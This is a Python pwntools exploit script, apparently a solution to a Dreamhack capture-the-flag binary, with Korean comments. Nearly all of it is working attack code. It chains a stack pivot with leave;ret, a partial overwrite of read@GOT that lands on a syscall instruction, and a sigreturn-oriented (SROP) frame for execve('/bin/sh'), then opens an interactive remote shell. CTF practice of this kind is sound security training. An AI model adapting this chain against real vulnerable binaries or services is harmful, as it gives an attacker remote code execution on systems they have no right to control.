from pwn import *
import time

context.binary = './prob'
context.arch = 'amd64'

elf = ELF('./prob')
libc = ELF('./libc.so.6', checksec=False)

HOST = "host8.dreamhack.games"
PORT = 13305

READ_GADGET = 0x401162
READ_PLT    = 0x401040
LEAVE_RET   = 0x401176
MOV_EAX_0   = 0x401185

CHAIN      = 0x404200
BINSH      = 0x404500
BINSH_AREA = 0x4044f0
FRAME      = 0x404510
NUM_CHUNKS = 8


# read 함수 내부에서 syscall opcode 위치 찾기
rd = libc.read(libc.sym['read'], 32)

GOT_BYTE = None
for i in range(len(rd) - 1):
    if rd[i] == 0x0f and rd[i + 1] == 0x05:
        GOT_BYTE = bytes([(libc.sym['read'] + i) & 0xff])
        break

if GOT_BYTE is None:
    log.failure("syscall byte not found")
    exit(1)

log.info(f"GOT overwrite byte: {GOT_BYTE.hex()}")


# SROP frame 구성
frame = SigreturnFrame()
frame.rax = constants.SYS_execve
frame.rdi = BINSH
frame.rsi = 0
frame.rdx = 0
frame.rip = READ_PLT
frame.rsp = 0x404f00

sigframe = bytes(frame)


sends = []

targets = [0x404020]

for k in range(NUM_CHUNKS + 1):
    targets.append(CHAIN + k * 0x30)

targets.append(BINSH_AREA)
targets.append(BINSH_AREA + 0x40)


# 첫 payload
sends.append(
    b'A' * 0x20 +
    p64(targets[0] + 0x20) +
    p64(READ_GADGET)
)


# fake chain 구성
for i, target in enumerate(targets):
    data = bytearray(0x30)

    if target == 0x404020:
        data[0x18:0x20] = p64(CHAIN)

    elif CHAIN <= target < CHAIN + (NUM_CHUNKS + 1) * 0x30:
        k = (target - CHAIN) // 0x30

        if k < NUM_CHUNKS:
            rbp_val = FRAME + k * 0x20 + 0x20
        else:
            rbp_val = BINSH

        data[0x00:0x08] = p64(0)
        data[0x08:0x10] = p64(MOV_EAX_0)
        data[0x10:0x18] = p64(rbp_val)
        data[0x18:0x20] = p64(READ_GADGET)

    elif target == BINSH_AREA:
        data[0x10:0x18] = b'/bin/sh\x00'
        data[0x18:0x20] = p64(READ_PLT)

    if i < len(targets) - 1:
        data[0x20:0x28] = p64(targets[i + 1] + 0x20)
        data[0x28:0x30] = p64(READ_GADGET)
    else:
        data[0x20:0x28] = p64(0x404060)
        data[0x28:0x30] = p64(READ_GADGET)

    sends.append(bytes(data))


# leave; ret 이동용 payload
extra = bytearray(0x30)
extra[0x00:0x08] = p64(LEAVE_RET)
extra[0x20:0x28] = p64(0x404038)
extra[0x28:0x30] = p64(READ_GADGET)
sends.append(bytes(extra))


# read@got 하위 1바이트를 syscall 위치로 덮기
sends.append(GOT_BYTE)


# sigreturn frame 쓰기
for k in range(NUM_CHUNKS):
    useful = sigframe[k * 0x20:min((k + 1) * 0x20, len(sigframe))]
    useful = useful.ljust(0x20, b'\x00')

    if k < NUM_CHUNKS - 1:
        nxt = CHAIN + (k + 1) * 0x30
    else:
        nxt = CHAIN + NUM_CHUNKS * 0x30

    sends.append(
        useful +
        p64(nxt) +
        p64(LEAVE_RET)
    )


# rax=15 만들기용
# read syscall이 15바이트를 읽으면 반환값 rax=15
# 이후 syscall 실행 시 rt_sigreturn 동작
sends.append(b'\x00' * 15)


def exploit():
    p = remote(HOST, PORT)

    for data in sends:
        p.send(data)

        if len(data) <= 1:
            time.sleep(0.3)
        else:
            time.sleep(0.02)

    time.sleep(0.5)

    log.success("Got shell!")
    p.interactive()


if __name__ == '__main__':
    exploit()